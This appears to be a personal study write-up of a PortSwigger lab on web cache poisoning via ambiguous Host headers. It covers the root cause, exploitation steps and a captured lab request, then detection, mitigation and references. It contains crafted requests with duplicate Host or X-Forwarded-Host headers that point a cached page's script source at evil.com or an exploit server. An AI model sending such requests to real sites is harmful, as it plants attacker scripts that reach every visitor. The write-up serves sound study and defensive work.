# Web Cache Poisoning via Ambiguous Requests

## Reference

PortSwigger Lab:

[https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests)

## Objective

- Exploit a cache poisoning vulnerability by crafting an **ambiguous HTTP request** that causes the cache and backend server to interpret the request differently.

- The goal is to:

  - Poison the cache

  - Inject malicious content

  - Deliver it to other users


## Vulnerability Overview

- This lab demonstrates a classic **request ambiguity issue**:

  - The **cache** interprets the request one way

  - The **backend application** interprets it differently

- Because of this mismatch, an attacker can:

  - Store a malicious response in the cache

  - Have that response served to legitimate users

- This is often caused by:

  - Multiple Host headers

  - Conflicting routing headers

  - Proxy/backend parsing inconsistencies


## Root Cause

- The cache uses one header to determine cache key

- The backend uses another header to generate content

- These differences create a desynchronization condition

> Example problem:

```http
Host: vulnerable-website.com
X-Forwarded-Host: attacker.com
```

> If:

- Cache keys on `Host`

- Backend generates content using `X-Forwarded-Host`

> You get cache poisoning.


## Exploitation Steps

### Step 1: Identify Cache Behavior

1. Intercept a request in Burp

2. Send to Repeater

3. Observe cache headers like:

```http
X-Cache: miss
```

```http
X-Cache: hit
```

> This confirms the response is cached.


### Step 2: Identify Host-Based Reflection

- Look for:

  - Absolute URLs

  - Script sources

  - Links generated using the Host header

- Example reflection:

```html
<script src="https://vulnerable-website.com/resources/js/tracking.js"></script>
```


### Step 3: Create Ambiguous Request

- Craft a request with conflicting host information:

```http
GET / HTTP/1.1
Host: vulnerable-website.com
X-Forwarded-Host: evil.com
```

- Or use multiple Host headers (depending on lab behavior):

```http
GET / HTTP/1.1
Host: vulnerable-website.com
Host: evil.com
```


### Step 4: Inject Malicious Payload

- Modify request so backend generates malicious script reference:

```http
X-Forwarded-Host: evil.com
```

- Response may now contain:

```html
<script src="https://evil.com/resources/js/tracking.js"></script>
```


### Step 5: Poison the Cache

- Send the malicious request.

> If:

  - Cache keys only on `Host`

  - But backend uses `X-Forwarded-Host`

> Then:

  - The poisoned response is cached

  - Future users receive the malicious script reference

- Check:

```http
X-Cache: hit
```


### Step 6: Deliver Exploit

- Now when a victim visits the site:

  - They receive cached page

  - Browser loads malicious JS from `evil.com`

  - Attack succeeds

## Impact

- Web cache poisoning can lead to:

  - Stored XSS

  - Credential theft

  - Session hijacking

  - Malware distribution

  - Persistent defacement

  - Mass exploitation of all cached users

> This is significantly worse than reflected attacks because:
> The attack persists until cache expires.

## Detection

- **Accept that the poisoning request is not the interesting event.** The request that plants the entry is a single, well-formed `GET /` that returns `200 OK`. Nothing at the edge distinguishes it from a cache miss caused by a cold node. What is detectable is the *unkeyed input it carries* and the *entry it leaves behind*.
- **Log the unkeyed headers, not just the keyed ones.** Most edge/CDN log formats record `Host`, method, path and `X-Cache` — and drop everything else. Explicitly add `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, `X-Original-URL` and a *count* of `Host` headers to the access-log format. A request arriving from the internet with two `Host` headers, or with an `X-Forwarded-Host` pointing at a domain you do not own, is the signature — and it is only visible if you logged the field.
- **Watch the miss-then-long-hit-run shape.** On a hot, normally near-100 %-hit URL, look for an isolated `X-Cache: miss` from one client IP followed immediately by a run of `hit` responses with a steadily climbing `Age`. Re-poisoning loops repeat that shape on a period slightly shorter than the TTL, so the same URL shows a regular miss spike every *n* seconds from the same source.
- **Diff the cached entry against origin.** Run a synthetic client that fetches your top cached URLs *through the edge* and compares the body to the same URL rendered at origin, alerting on any absolute URL, `<script src>`, `<link href>` or form action whose host is not on an allow-list. This is the one check that sees the poisoned entry itself rather than inferring it from traffic.
- **Treat `Vary` drift as a cache-key change.** A response that suddenly gains or loses a `Vary` header, or lists a header the origin never varies on, means the effective cache key moved — either a deploy you know about, or an unkeyed input that just became keyed (or vice-versa). Both deserve a look; only one of them is on the change calendar.
- **Let victims' browsers report it.** A CSP `report-uri` / `report-to` violation naming an unfamiliar script host is frequently the *first* real evidence, because it arrives from the delivery side after the entry is already serving. Correlate the reported URL with your edge logs for that path.

> [!note]
> Honest assessment: at the moment of poisoning this attack is close to invisible. Reliable detection comes from content-level monitoring of what the cache is *serving* and from client-side violation reports — not from a request signature.

**False-positive shape.** Legitimate multi-tenant, vanity-domain and reverse-proxy setups genuinely send `X-Forwarded-Host`, so the header alone is noise unless you baseline which values are expected per route. Purges, deploys and TTL expiry all produce miss bursts and hit-ratio dips. Geo-variants, A/B tests and personalised fragments mean "many users got the same body" is normal. Alert on *foreign host in a cached response*, not on *header present*.

## Mitigation

- To prevent ambiguous request cache poisoning:

  - Normalize and strictly validate Host headers

  - Do not trust `X-Forwarded-Host` from users

  - Configure cache and backend to interpret requests identically

  - Use a strict cache key policy

  - Drop duplicate Host headers

  - Enforce canonical hostname at proxy layer

## Key Concept

> Cache poisoning happens when two systems disagree about how to interpret a request.

That disagreement becomes the attack surface.


```http
GET / HTTP/1.1
Host: 0a760036048d37ae80f53ae900a40094.h1-web-security-academy.net
Host: exploit-0ab500a0047a375980da396201f50074.exploit-server.net
Cookie: session=RW6HXkwUOBBb0YKiHO3oZULfpPb49U9S; _lab=46%7cMCwCFCgWnk1xKHxoO0K5j6a0MO8YTtoIAhQyFPofdKPUpj0iHBzWx58HmnIEYz0cpIE1Yp7KREyINH3CPE9gwo%2fh4N0z663mx2RUOXtn8M3vnwfeIszpx6H1j0rVJnk5I88pMCMSp9ShA6J%2buTJBePVcqdwLFMfFNGpAdJaaeY%2bZUYm%2fYbA%3d
Cache-Control: max-age=0
Sec-Ch-Ua: "Chromium";v="129", "Not=A?Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.6668.71 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://portswigger.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
Connection: keep-alive


```

## References

- [PortSwigger Web Security Academy — Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [PortSwigger Web Security Academy — Exploiting cache implementation flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws)
- [PortSwigger Research — Practical Web Cache Poisoning (James Kettle)](https://portswigger.net/research/practical-web-cache-poisoning)
- [PortSwigger Research — Web Cache Entanglement (James Kettle)](https://portswigger.net/research/web-cache-entanglement-novel-pathways-to-poisoning)
- [RFC 9111 — HTTP Caching](https://www.rfc-editor.org/rfc/rfc9111.html)
- [RFC 9110 §12.5.5 — the `Vary` header field](https://www.rfc-editor.org/rfc/rfc9110.html#name-vary)
- [CWE-444 — Inconsistent Interpretation of HTTP Requests ('HTTP Request Smuggling')](https://cwe.mitre.org/data/definitions/444.html)
- [CWE-524 — Use of Cache Containing Sensitive Information](https://cwe.mitre.org/data/definitions/524.html)

---

## Related
- [[HTTP-Host-Header-Attacks]] — parent host-header attack overview
- [[Basic-Password-Reset-Poisoning]] — host-header attack family
- [[Host-Header-Authentication-Bypass]] — host-header attack family
- [[Lab-Host-Validation-Bypass-via-Connection-State-Attack]] — ambiguous request handling
- [[HTTP-Request-Smuggling]] — smuggling is a delivery vector for cache poisoning
